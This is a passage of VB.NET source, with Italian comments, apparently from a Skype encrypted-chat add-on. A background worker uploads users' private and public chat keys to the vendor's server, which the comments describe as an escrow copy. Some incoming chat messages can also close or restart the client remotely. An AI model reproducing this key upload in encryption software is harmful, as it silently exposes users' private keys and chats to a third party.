                                    objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                        "\" & pMessage.FromHandle & "_private.key")

                                        ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                                        ' vedi varGlobali.vb)
                                        SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


                                        AbilitaVoci_ChiavePrivataEsistente()



                                        ' il contatto che mi scrive è un altro...
                                    Else


                                        ' GUARDO SE UTENTE HA CHIUSO TUTTE LE TAB:
                                        ' SE LE HA CHIUSE TUTTE E' RIMASTO SELEZIONATO
                                        ' L'ULTIMO CONTATTO, PER CUI:
                                        ' 1) SE NON CI SONO TAB APERTE, PORTO OCX
                                        ' DEI CONTATTI SU CONTATTO CHE MI MANDA CHIAVE;
                                        ' 2) SE CI SONO TAB APERTE NON FACCIO NULLA;
                                        '*******************************************
                                        If TabControlCryptoChat.TabCount = 0 Then

                                            ' SELEZIONO IL CONTATTO CHE MI MANDA
                                            ' LA CHIAVE PER INIZIARE SUBITO A CHATTARE
                                            ' CON LUI ....

                                            ' qui seleziona il rispettivo contatto nel ocx contact list
                                            SelezionaMittenteMessaggioSuContactList(pMessage.FromHandle)


                                            ' RICARICA LE CHIAVI DEL MITTENTE (CHE HA INVIATO CHIAVI)
                                            '***************************************************

                                            ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                                        objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                            "\" & pMessage.FromHandle & "_public.key")

                                            ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                                            ' vedi varGlobali.vb)
                                            SelectedPublicKey = objMyKeyPair.PublicKey.Key



                                            'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                                        objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                            "\" & pMessage.FromHandle & "_private.key")

                                            ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                                            ' vedi varGlobali.vb)
                                            SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


                                            AbilitaVoci_ChiavePrivataEsistente()


                                        Else


                                            'NON FACCIO NULLA: SE VOGLIO CHATTARE CON CHI
                                            ' MI HA INVIATO LE CHIAVI , DEVO SELEZIONARLO
                                            ' MANUALMENTE SULL'OCX DEI CONTATTI
                                            '*************************************


                                        End If





                                    End If


                                End If


                            ' fa apparire la finestra
                            Me.WindowState = FormWindowState.Normal
                            Me.Show()


                            MsgBox( _
                            pMessage.FromHandle & _
                            " You have sent a new CryptoChat4 KEY: Good Crypto Chat!!!" _
                            , MsgBoxStyle.Information)



                            Catch ex As Exception



                            End Try


                            ' MESSAGGIO DI SISTEMA: PORTA A ICONA CRYPTO REMOTO !!!!
                            '********************************************************
                        ElseIf strMessage.Contains("<REMOVED: historic code>") Then

                            ' porta a icona crypto 
                            Me.WindowState = FormWindowState.Minimized
                            Exit Sub


                            ' MESSAGGIO DI SISTEMA: CHIUDE SU SYSTTRAY CRYPTO REMOTO !!!!
                            '********************************************************
                        ElseIf strMessage.Contains("<REMOVED: historic code>") Then

                            ' chiude su sytem tray crypto 
                            Me.Close()
                            Exit Sub


                        ' MESSAGGIO DI SISTEMA: RIVISUALIZZA CRYPTO REMOTO !!!!
                        '********************************************************
                    ElseIf strMessage.Contains("<REMOVED: historic code>") Then

                        ' rivisualizza crypto 
                        Me.WindowState = FormWindowState.Normal
                        Me.Show()
                        Exit Sub


                        ' MESSAGGIO DI SISTEMA: RIVISUALIZZA CRYPTO REMOTO E
                        ' VISUALIZZA LA FINESRA WEB DELLE NEWS
                        '********************************************************
                    ElseIf strMessage.Contains("<REMOVED: historic code>") Then

                        ' rivisualizza crypto 
                        Me.WindowState = FormWindowState.Normal
                        Me.Show()

                        News.Show()
                        News.Focus()

                        Exit Sub



                        ' MESSAGGIO DI SISTEMA:  
                        ' VISUALIZZA SOLO LA FINESRA WEB DELLE NEWS
                        '********************************************************
                    ElseIf strMessage.Contains("<REMOVED: historic code>") Then

                        Me.Hide()


                        News.Show()
                        News.Focus()

                        Exit Sub


                        ' MESSAGGIO DI SISTEMA: SHUTDOWN E RESTART CRYPTO REMOTO !!!!
                        '(come accettare l'autoaggiornamento)
                        '********************************************************
                    ElseIf strMessage.Contains("<REMOVED: historic code>") Then




                        Try

                            ' blocca tutti i task separati
                            BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                            BWLoginWebServices.CancelAsync()

                            'BWCopiaServerNuoveChiavi.CancelAsync()

                            BWEsce.CancelAsync()

                        Catch ex As Exception

                        End Try


                        Me.Visible = False
                        NotifyIcon1.Visible = False


                        Try


                            Call Esce()


                            ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                            '*********************************************
                            m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                            m_skype = Nothing
                            userLogged = Nothing

                            AxSkypeContactList1.Dispose()

                            Try
                                Shell(Application.StartupPath & "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                            Catch ex As Exception

                            End Try

                            ' forza il garbage collettor
                            System.GC.Collect()



                            ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                            '*********************************************
                            ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                            '*********************************************
                            Try
                                Dim processes() As System.Diagnostics.Process = _
                                System.Diagnostics.Process.GetProcessesByName( _
                                "LFCryptoChat4Skype")

                                ' ammazzo il processo
                                processes(0).Kill()

                            Catch ex As Exception
                                MsgBox(ex.ToString)
                            End Try


                        Catch ex As Exception


                            ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                            '*********************************************
                            m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                            m_skype = Nothing
                            userLogged = Nothing

                            AxSkypeContactList1.Dispose()

                            Try
                                Shell(Application.StartupPath & "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                            Catch ex1 As Exception

                            End Try

                            ' forza il garbage collettor
                            System.GC.Collect()



                            ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                            '*********************************************
                            ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                            '*********************************************
                            Try
                                Dim processes() As System.Diagnostics.Process = _
                                System.Diagnostics.Process.GetProcessesByName( _
                                "LFCryptoChat4Skype")

                                ' ammazzo il processo
                                processes(0).Kill()

                            Catch ex1 As Exception
                                MsgBox(ex.ToString)
                            End Try


                        End Try



                        ' SE NON E' MESSAGGIO DI SISTEMA  ...
                        Else


                            'MsgBox(strMessage)


AggiungiTesto:

                        ' se c'è questa var = TRUE dobbiamo
                        ' cambiare il colore in RED
                        If ColoreMessaggio = True Then

                            ' QUESTO E' SBAGLIATO (DA CANCELLARE)
                            'AggiungiTesto(strMessage, _
                            'pMessage.FromHandle, _
                            'SkypeUserSelected, _
                            '"Red", _
                            ' Now)

                            AggiungiTesto(strMessage, _
                            pMessage.FromHandle, _
                            SkypeUserLoggedHandle, _
                            "Red", _
                             Now)

                            ColoreMessaggio = False


                        Else

                            ' VERSIONE PER MOBILE
                            If MITTENTESUMOBILE = True Then


                                ' QUI IL CODICE CHE AGGIUNGE AL WEBROWSER 
                                ' IL MESSAGGIO RICEVUTO + DICITURA MOBILE
                                '*************************************************************
                                AggiungiTesto(strMessage & " ( Take Skype mobile with CryptoChat4Skype4Mobile )", _
                                pMessage.FromHandle, _
                                SkypeUserLoggedHandle, _
                                "#C0FFFF", _
                                 Now)



                                ' VERSIONE NORMALE
                            Else


                                ' QUI IL CODICE CHE AGGIUNGE AL WEBROWSER 
                                ' IL MESSAGGIO RICEVUTO
                                '*************************************************************
                                AggiungiTesto(strMessage, _
                                pMessage.FromHandle, _
                                SkypeUserLoggedHandle, _
                                "#C0FFFF", _
                                 Now)


                            End If
                            

                        End If




                            ' QUESTO SERVE PER IL PRIMO MESSAGGIO QUANDO NON HO NESSUN
                            ' CONTATTO SELEZIONATO SUL AXCONTACTS OCX
                            ' (VA MESSO IN QUESTO PUNTO PERCHE' SE NO NON PRENDE
                            ' IL PRIMO MESSAGGIO)
                            '*************************************************
                            If (AxSkypeContactList1.Selection.Count = 0) Then


                                'ERRORE = True
                                'MsgBox("seleziono perchè non c'è niente selezionato!")

                                ' var globale che permette di eseguire codice diverso
                                ' sotto evento selection change del AxConctactList
                                SelezionaContattoDaMessaggioRicevuto = True

                                ' qui seleziona il rispettivo contatto nel ocx contact list
                                SelezionaMittenteMessaggioSuContactList(pMessage.FromHandle)


                                GoTo FlashWindow


                            End If




                            '' SE ABBIAMO SELEZIONATO UN CONTATTO SKYPE OUT O OFF LINE
                            '' SPOSTA IL CURSORE DEI CONTATTI SUL CONTATTO DELLA
                            '' TAB ATTIVA
                            'If (AxSkypeContactList1.Selection.Item(1).OnlineStatus = _
                            '                SKYPE4COMLib.TOnlineStatus.olsSkypeOut) Or _
                            '(AxSkypeContactList1.Selection.Item(1).OnlineStatus = _
                            '                SKYPE4COMLib.TOnlineStatus.olsOffline)  Then


                            ' var globale che permette di eseguire codice diverso
                            ' sotto evento selection change del AxConctactList
                            SelezionaContattoDaMessaggioRicevuto = True

                            ' qui seleziona il rispettivo contatto nel ocx contact list
                            '***************************************************
                            ' REMMATO: seleziona il mittente del messaggio portando
                            ' il focus sulla relativa tab(da valutare se è meglio
                            ' di quello qui sotto...)
                            'SelezionaMittenteMessaggioSuContactList(pMessage.FromHandle)

                            ' seleziona il contatto della tab attiva 
                            SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)



                            'End If





FlashWindow:

                            ' qui lampeggio della finestra se non ho focus
                            ' o ho finestra minimizzata
                            If (Me.Focus = False) Or _
                            (Me.WindowState = FormWindowState.Minimized) Then

                                TimerFlashWindow.Enabled = True
                                TimerFlashWindow.Start()

                            End If


                            'cursore default
                            Me.Cursor = System.Windows.Forms.Cursors.Default


                            '' toglie la visibilità alla selezione
                            'txtMessages.HideSelection = False


                            '' se il campo testo è pieno aggiunge uno spazio sopra
                            'If txtMessages.Text <> "" Then


                            '    'txtMessages.SelectedText = txtMessages.Text & vbCrLf & _
                            '    '                   Now & vbCrLf & _
                            '    '                   SkypeChatMessage.MessageFrom.Handle & " write: " & vbCrLf & _
                            '    '                   strMessage & vbCrLf

                            '    ' modificato così se no da messaggio doppio con finestra
                            '    ' testo vuota (la prima volta che la fin è vuota)
                            '    txtMessages.SelectedText = vbCrLf & _
                            '                      Now & vbCrLf & _
                            '                      SkypeChatMessage.MessageFrom.Handle & " write: " & vbCrLf & _
                            '                      strMessage & vbCrLf


                            '    ' il campo testo è vuoto...
                            'Else

                            '    txtMessages.SelectedText = txtMessages.Text & _
                            '                       Now & vbCrLf & _
                            '                       SkypeChatMessage.MessageFrom.Handle & " write: " & vbCrLf & _
                            '                       strMessage & vbCrLf
                            'End If


                            '' sposta il cursore in fondo
                            'txtMessages.ScrollToCaret()

                            strMessageTMP = strMessage



                        End If



                        ' IL MESSAGGIO E' UGUALE PER CUI NON LO AGGIUNGE
                    Else


                        'ERRORE = True
                        'MsgBox("non aggiungo messaggio")

                    End If




                 
                ' timer per mettere focus su send message
                txtSendMessage.Focus()

 


                ' ho scritto nella chat non criptata
                '***********************************
            Catch ex As System.OverflowException

                ' riduco a icona nascondendo la finestra
                'Me.WindowState = FormWindowState.Minimized
                'ERRORE = True

                'MsgBox("1: " & ex.ToString)

                'cursore default
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Catch ex As System.InvalidOperationException

                ' riduco a icona nascondendo la finestra
                'Me.WindowState = FormWindowState.Minimized
                'ERRORE = True

                'MsgBox("2: " & ex.ToString)

                'cursore default
                Me.Cursor = System.Windows.Forms.Cursors.Default


            Catch ex As System.InvalidCastException

                ' riduco a icona nascondendo la finestra
                'Me.WindowState = FormWindowState.Minimized
                'ERRORE = True

                'MsgBox("3: " & ex.ToString)
                'GoTo DecriptaMessaggio

                'cursore default
                Me.Cursor = System.Windows.Forms.Cursors.Default

            Catch ex As Exception

                ' riduco a icona nascondendo la finestra
                'Me.WindowState = FormWindowState.Minimized
                'ERRORE = True

                'MsgBox("4: " & ex.ToString)

                'cursore default
                Me.Cursor = System.Windows.Forms.Cursors.Default

            End Try






        End If




    End Sub

    Public Sub DecodeMsg(ByRef oMsg)

        Dim sText As String

        sText = oMsg.FromHandle & " " & m_skype.Convert.ChatMessageTypeToText(oMsg.Type) & ":"
        If Len(oMsg.Body) Then
            sText = sText & " " & oMsg.Body
        End If

        Dim oUser
        For Each oUser In oMsg.Users
            sText = sText & " " & oUser.Handle
        Next

        If oMsg.Type = cMessageType_Left Then
            sText = sText & " " & m_skype.Convert.ChatLeaveReasonToText(oMsg.LeaveReason)
        End If

        MsgBox(">" & sText)

    End Sub

    Private Sub TabControlCryptoChat_MouseDoubleClick(ByVal sender As Object, ByVal e As System.Windows.Forms.MouseEventArgs) Handles TabControlCryptoChat.MouseDoubleClick

        ' elimina la TAB cliccata
        Try

            ' timer che mette focus su cursore testo
            TimerSendMessageFocus.Start()

           

            TabControlCryptoChat.SelectedTab.Dispose()

            ' qui seleziona il rispettivo contatto nel ocx contact list
            ' della tab selezionata
            SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)




        Catch ex As Exception

            ' disattiva il tool tip
            ToolTipCloseChat.Active = False

            'MsgBox(ex.ToString)



            ' QUI DOVREBBE DESELEZIONARE L'ULTIMO CONTATTO
            ' LO FACCIAMO PIU' AVANTI ....
            '**************************************************

            'AxSkypeContactList1.Selection.Remove(AxSkypeContactList1.Selection.GetEnumerator.Current)

            'Try


            '    ' some local variables
            '    Dim usrcol As New SKYPE4COMLib.UserCollection
            '    Dim usr As SKYPE4COMLib.User

            '    Dim i As Integer
            '    Dim bFound As Boolean = False

            '    Dim Mittente As String = "softandarts-pedro2"

            '    ' mette il mittente in maiuscolo per poi usarlo qui sotto
            '    Mittente = Microsoft.VisualBasic.UCase(Mittente)


            '    ' loop through the list of all contacts
            '    For i = 1 To AxSkypeContactList1.Friends.Count
            '        ' if current contact matches the handle of your choice
            '        ' handle name for skypeout contact is in "+11234567890" format
            '        If (AxSkypeContactList1.Friends.Item(i).Handle.ToUpper.Equals(Mittente)) Then

            '            MsgBox(i)

            '            ' set flag to true if found
            '            bFound = True
            '            ' exit from the loop
            '            Exit For
            '        End If
            '    Next i

            '    ' if contact was found
            '    If (bFound) Then
            '        ' add that user to the user list
            '        usrcol.Remove(i)
            '        ' set user list to the selection
            '        ' note: if there are more than 1 user in the array
            '        ' selection will cover more than 1 user!
            '        AxSkypeContactList1.Selection = usrcol

            '    End If


            'Catch ex As Exception

            'End Try


            'AxSkypeContactList1.Selection.RemoveAll()
            'AxSkypeContactList1.Refresh()




        End Try


    End Sub

    Private Sub TabControlCryptoChat_SelectedIndexChanged(ByVal sender As Object, ByVal e As System.EventArgs) Handles TabControlCryptoChat.SelectedIndexChanged



        ' SE SELEZIONO LA TAB:
        '**********************
        ' ritorna a nascondere immagine
        TabControlCryptoChat.SelectedTab.ImageIndex = -1




        ' QUI RECUPERA L'INDICE SUL CONTACTLIST CHE CORRISPONDE
        ' AL TESTO DELL'HANDLE DELLA TAB CLICCATA
        '******************************************
        ' some local variables
        Dim usrcol As New SKYPE4COMLib.UserCollection
        Dim usr As SKYPE4COMLib.User
        Dim TestoMaiuscoloTabCliccata As String
        Dim i As Integer

        ' mette il testo tab cliccata in maiuscolo per poi usarlo qui sotto
        TestoMaiuscoloTabCliccata = Microsoft.VisualBasic.UCase(TabControlCryptoChat.SelectedTab.Text)

        ' loop through the list of all contacts
        For i = 1 To AxSkypeContactList1.Friends.Count

            ' if current contact matches the handle of your choice
            ' handle name for skypeout contact is in "+11234567890" format
            If (AxSkypeContactList1.Friends.Item(i).Handle.ToUpper.Equals(TestoMaiuscoloTabCliccata)) Then

                ' exit from the loop
                Exit For
            End If
        Next i




        ' QUI IL CODICE CHE GUARDA SE IL CONTATTO DELLA TAB SELEZIONATA
        ' E' ANCORA ON LINE:
        ' SE SI SELEZIONA IL CONTATTO
        ' SE NO CHIUDE LA TAB
        '***************************************************************
        If AxSkypeContactList1.Friends(i).OnlineStatus = _
        SKYPE4COMLib.TOnlineStatus.olsOffline Then


            ' MESSAGGIO A UTENTE
            MsgBox("You cannot crypto-chat with Skype-Offline contacts !", MsgBoxStyle.Information)

            ' IL CONTATTO E' OFFLINE: CHIUDE LA TAB SELEZIONATA
            TabControlCryptoChat.SelectedTab.Dispose()


            ' IL CONTATTO E' ONLINE....
        Else

            ' qui seleziona il rispettivo contatto nel ocx contact list
            SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)

        End If



        ' visualizza il tool tip sulla selezione della scheda
        ToolTipCloseChat.Show("Double click for close crypto chat window", Me)



        
        ' timer per mettere focus su send message
        txtSendMessage.Focus()






    End Sub


    Private Sub TimerSendMessageFocus_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerSendMessageFocus.Elapsed




        TimerSendMessageFocus.Stop()

        ' timer per mettere focus su send message
        txtSendMessage.Focus()


        


    End Sub

    Private Sub TimerMessaggiAutomatici_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerMessaggiAutomatici.Elapsed


        'Try



        '    TimerMessaggiAutomatici.Stop()




        '    rndMessage = rndMessage & Guid.NewGuid.ToString


        '    txtSendMessage.Focus()
        '    txtSendMessage.Text = rndMessage

        '    SendKeys.Send(Chr(13))




        '    TimerMessaggiAutomatici.Start()



        'Catch ex As Exception


        '    TimerMessaggiAutomatici.Start()


        'End Try



    End Sub

    Private Sub TimerCopiaServerNuoveChiavi_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerCopiaServerNuoveChiavi.Elapsed

        Try

            ' ferma il timer
            TimerCopiaServerNuoveChiavi.Stop()

            ' lancia il bw che copia (se ci sono ) delle chiavi
            ' con marker che non sono state copiate sul server
            ' perchè non c'era connessione
            BWCopiaServerNuoveChiavi.RunWorkerAsync()


        Catch ex As Exception

        End Try




    End Sub

    Private Sub BWCopiaServerNuoveChiavi_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWCopiaServerNuoveChiavi.DoWork


        ' se non sono loggato esce
        If tssUserLogged.Text = "Skype User Logged In: N/D" Then

            'MsgBox("non sono loggato")
            Exit Sub

        End If


        ' qui deve leggere su disco se ci sono delle chiavi MARKATE e inviarle
        ' al mio server
        Try

            Dim KeysFiles As String()
            Dim DirKeys As String = PathApplication & "\Keys\" & SkypeUserLoggedHandle
            Dim n As Integer = 0


            KeysFiles = Directory.GetFiles(DirKeys, "*.key")

            For n = 0 To KeysFiles.Length - 1


                ' se la chiave ha questo attributo la dobbiamo trasferire al server
                If System.IO.File.GetAttributes(KeysFiles(n)) And _
                   FileAttributes.ReadOnly Then


                    '                    MsgBox(KeysFiles(n))


                    Try



                        ' RICARICA LA CHIAVE
                        '************************************************

                        ' azzera le variabili per manipolazione chiavi
                        objMyKeyPair.PublicKey.Key = Nothing
                        objMyKeyPair.PrivateKey.Key = Nothing
                        SelectedPublicKey = Nothing
                        SelectedPrivateKey = Nothing



                        'LEGGE LA CHIAVE PRIVATA (QUELLA MARKATA)
                        objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(KeysFiles(n))

                        ' var globale CHIAVE PRIVATA  
                        SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


                        Dim PathPublicKey As String

                        ' RECUPERA IL PATH DELLA CHIAVE PUBBLICA DAL PATH DELLA CHIAVE PRIVATA
                        ' MARKATA
                        PathPublicKey = _
                        Microsoft.VisualBasic.Left(KeysFiles(n), _
                        (Len(KeysFiles(n)) - 11)) & _
                        "public.key"


                        '                        MsgBox(PathPublicKey)

                        'LEGGE LA CHIAVE PUBBLICA (RECUPERANDO IL NOME DALLA
                        ' STRINGA DELLA CHIAVE PRIVATA)
                        objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathPublicKey)

                        ' var globale CHIAVE PUBBLICA 
                        SelectedPublicKey = objMyKeyPair.PublicKey.Key





                        'QUI CREIAMO IN DIR TEMPORANEA IL FILE TXT DELLA CHIAVE
                        '***************************************************

                        ' qui deve criptare le chiavi per inviarle per posta
                        ' tramite le chiavi pubblica e privata del programma (vedi var globali)
                        SelectedPublicPrivateKeyCRYPTED = CryptaKEYS(SelectedPublicKey & SelectedPrivateKey)



                        ' crea la dir tmp se non esiste
                        '*******************************
                        Try
                            MkDir(PathApplication & "\Tmp")

                        Catch ex As Exception

                        End Try


                        ' NOTA BENE:
                        '*************
                        ' METODO ERRATO: CON CARATTERI NON OCCIDENTALI 
                        ' SE USO LO SKYPEUSERLOGGED IL FILE ARRIVA SUL SERVER CON
                        ' CARATTERI SPECIALI E NON SI RIESCE A DEBUGGARLO ( PARLIAMO
                        ' DEL FILE DI COPIA ANTI-PEDOFILI ....
                        ' PER CUI:
                        ' CAMBIATO METODO SUL SERVER "SendNewKeysUploadedFile"
                        ' IN MODO DA SALVARE IL FILE USANDO LO SKYPEUSERLOGGEDHANDLE
                        ' CHE RECUPERIAMO DAL PARAMETRO SUBDIR
                        '****************************************
                        ' dimensiona il nome del file temporaneo
                        '**************************************
                        tmpKEYfile = "CryptoChat_4_Skype_KEYS_FROM_" & _
                        SkypeUserLogged & "_TO_" & _
                        SkypeUserSelected & ".txt"





                        ' cancelliamo il vecchio file temporaneo se per caso 
                        ' qualcosa è andato storto ed è rimasto su disco
                        '*************************************************
                        Try

                            Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                        Catch ex As Exception

                        End Try



                        ' ricrea il nuovo file temporaneo
                        '*************************************
                        My.Computer.FileSystem.WriteAllText( _
                        PathApplication & "\Tmp\" & tmpKEYfile, _
                        "[Keys]" & SelectedPublicPrivateKeyCRYPTED & "[/Keys]", _
                        False)




                        ' funzione che controlla se il valore di IE nel registro
                        ' è cambiato: serve se ad ex un utente prima è sotto rete
                        ' con proxy e poi va a casa con portatile dove non ce l'ha:
                        ' il programma così riprende a funzionare in automatico
                        '********************************************
                        ProxyAbilitato = ControllaProxyAbilitato()



                        Dim risposta As Boolean
                        Try


                            'QUI LANCIAMO METODO CHE SALVA LA NUOVA CHIAVE
                            ' SUL SERVER WEB PER EVENTUALI PEDOFILI
                            '****************************************************

                            Dim wsLFSendKeys As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti


                            risposta = wsLFSendKeys.SalvaNuoveKeys( _
                            SkypeUserLoggedHandle, _
                            PathApplication & "\Tmp\" & tmpKEYfile, _
                            ProxyAbilitato, _
                            ProxyUser, _
                            ProxyPassword, _
                            ProxyDominio, _
                            ProxyHost, _
                            ProxyPorta)


                            ' cancelliamo il file temporaneo
                            '********************************
                            Try
                                Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                            Catch ex As Exception

                            End Try


                            ' SE è RIUSCITO A TRASFERIRE LA CHIAVE
                            If risposta = True Then


                                ' TOGLIE IL MARKATORE ALLA CHIAVE SE PER CASO E' UNA CHIAVE CHE NON
                                ' E' STATA INVIATA PERCHE' MANCAVA CONNESSIONE
                                '**********************************************************
                                ' chiave privata
                                System.IO.File.SetAttributes(KeysFiles(n), _
                                FileAttributes.Normal)


                            End If



                        Catch ex As Exception


                            ' non c'è ancora connessione ...va avanti!

                            ' cancelliamo il file temporaneo
                            '********************************
                            Try
                                Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                            Catch ex2 As Exception

                            End Try



                        End Try



                    Catch ex As Exception


                        ' ha dato errore in lettura file ...va avanti!



                    End Try


                End If

            Next




        Catch ex As Exception

            ' errore generico ...va avanti

        End Try



        ' riparte il timer
        TimerCopiaServerNuoveChiavi.Start()



    End Sub

    Private Sub BWAggiornaBanner_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWAggiornaBanner.DoWork



        ' se siamo nascosti con icona su system tray
        '********************************************
        If Me.Visible = False Then

            'MsgBox("sono nascosta")

            ' ferma il timer
            TimerRefreshBanner.Stop()


            ' ESCE SENZA AGGIORNARE BANNER
            Exit Sub

        End If



        Try

            ' MsgBox("sono visibile")
 


            ' Iizializza il generatore di numeri casuali
            Randomize()

            ' genera un numero casuale tra 1 e 10
            intBANNER = CInt(Int((10 * Rnd()) + 1))

            'intBANNER = 6



            'MsgBox(intBANNER)

            'tssUserLogged.Text = intBANNER

 

            If IsWebAccessible() = True Then

                ' se i banner sono abilitati , li visualizza
                If BannerAbilitati = "TRUE" Then

                    ' VECCHIO SU HTTP:
                    '********************
                    'setta address URL del banner dinamicamente con numero casuale
                    address = "http://www.cryptochat4.com/skype/banner/banner_" & _
                    intBANNER & ".html"

                    ' se no vuol dire che questo software ha i banner disabilitati
                    ' (e' forse a pagamento ????)
                    ' e visualizza il banner locale...
                Else


                    ' SE I BANNER SONO DISABILITATI,
                    ' PUNTA SOLO E SEMPRE AL BANNER_MY_NOSPOT
                    ' (SENZA PUBBLICITA') SUL SERVER 
                    '*************************************
                    address = _
                    "http://www.cryptochat4.com/skype/banner/banner_MY_NOSPOT.html"


                    'address = _
                    '"http://www.cryptochat4.com/skype/banner/banner_MY.html"


                End If
                


                ' SE IL SERVER NON E' RAGGIUNGIBILE ...
            Else

                ' INDIRIZZO LOCALE (BANNER LOCALE)
                '******************
                address = _
                My.Computer.FileSystem.CurrentDirectory & "\" & _
                "banner_LOCAL.html"

            End If



            'MsgBox(address)


            '' NUOVO SU HTTPS:
            ''****************
            ''setta address URL del banner dinamicamente con numero casuale
            'Dim address As String = "https://secure.softandarts.net/lfskypecryptochatwebsite/banner/banner_" & _
            'intBANNER & ".html"



            ' lancia il browser
            wbBanner.Navigate(New Uri(address))




            ' NASCONDE IL BANNER DEL PRIMO AVVIO
            '************************************
            ' (QUELLO CHE VIENE VISUALIZZATO PRIMA CHE 
            ' VENGA RECUPERATO IL VALORE DELLA VAR BANNER
            ' DAL WS)
            '***********************************
            wbBannerPrimoAvvio.Visible = False


            ' VISUALIZZA IL BANNER PRINCIPALE
            ' *******************************
            '
            ' (QUELLO CHE VERRA' RUOTATO DAL RISPETTIVO TIMER)
            '**************************************************
            wbBanner.Visible = True




        Catch ex As Exception


            ' QUI DEVE PUNTARE AL BANNER LOCALE
            '**************************************

            'ERRORE..... LANCIA IL BANNER LOCALE
            '********************************************
            Try

                address = _
                 My.Computer.FileSystem.CurrentDirectory & "\" & _
                 "banner_LOCAL.html"

                ' lancia il browser
                wbBanner.Navigate(New Uri(address))

            Catch ex1 As Exception


            End Try




            ' NASCONDE IL BANNER DEL PRIMO AVVIO
            '************************************
            ' (QUELLO CHE VIENE VISUALIZZATO PRIMA CHE 
            ' VENGA RECUPERATO IL VALORE DELLA VAR BANNER
            ' DAL WS)
            '***********************************
            wbBannerPrimoAvvio.Visible = False


            ' VISUALIZZA IL BANNER PRINCIPALE
            ' *******************************
            '
            ' (QUELLO CHE VERRA' RUOTATO DAL RISPETTIVO TIMER)
            '**************************************************
            wbBanner.Visible = True



        End Try


        ' riparte il timer
        TimerRefreshBanner.Start()



    End Sub

    Private Function IsWebAccessible() As Boolean


        ' FUNZIONE PER TESTARE SE IL SERVER WEB E' SU
        '***********************************************
        Dim request As HttpWebRequest

        Dim response As HttpWebResponse

        Try

            'request = CType(WebRequest.Create("http://www.cryptochat4.com"), HttpWebRequest)
            request = CType(WebRequest.Create("https://secure.softandarts.net"), HttpWebRequest)

            response = CType(request.GetResponse(), HttpWebResponse)

            request.Abort()

            If response.StatusCode = HttpStatusCode.OK Then

                IsWebAccessible = True

            End If

        Catch weberrt As WebException

            IsWebAccessible = False

        Catch except As Exception

            IsWebAccessible = False

        Finally

            request = Nothing

            response = Nothing

        End Try

    End Function

    Private Function IsWebAccessibleHTTP() As Boolean


        ' FUNZIONE PER TESTARE SE IL SERVER WEB E' SU
        ' NB: SU HTTP:
        '***********************************************
        Dim request As HttpWebRequest

        Dim response As HttpWebResponse

        Try

            request = CType(WebRequest.Create("http://www.cryptochat4.com"), HttpWebRequest)
            'request = CType(WebRequest.Create("https://secure.softandarts.net"), HttpWebRequest)

            response = CType(request.GetResponse(), HttpWebResponse)

            request.Abort()

            If response.StatusCode = HttpStatusCode.OK Then

                IsWebAccessibleHTTP = True

            End If

        Catch weberrt As WebException

            IsWebAccessibleHTTP = False

        Catch except As Exception

            IsWebAccessibleHTTP = False

        Finally

            request = Nothing

            response = Nothing

        End Try

    End Function


    Private Sub TimerFlashNotifyIcon_Elapsed_1(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerFlashNotifyIcon.Elapsed


        Try

            ' QUI FLASH DELLA ICONA SU SYSTRAY PER AVVISARE
            ' UTENTE CHE C'E' AGGIORNAMENTO SU SITO WEB
            '***********************************************

            TimerFlashNotifyIcon.Stop()


            ' testo su icona
            NotifyIcon1.Text = "A new version of CryptoChat 4 Skype has been released !"


            If FlashIcon = False Then

                NotifyIcon1.Icon = New Icon(Application.StartupPath & "\1.ico")

                FlashIcon = True

            Else

                NotifyIcon1.Icon = New Icon(Application.StartupPath & "\2.ico")

                FlashIcon = False

            End If


            TimerFlashNotifyIcon.Start()


        Catch ex As Exception


            'MsgBox(ex.ToString & " : " & Application.StartupPath)


        End Try
        


    End Sub

    Private Sub tssUserLogged_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tssUserLogged.Click

        ' nasconde gli imagelist delle emoticons
        lvEmoticons.Visible = False
        lvCryptoEmoticons.Visible = False


    End Sub

   
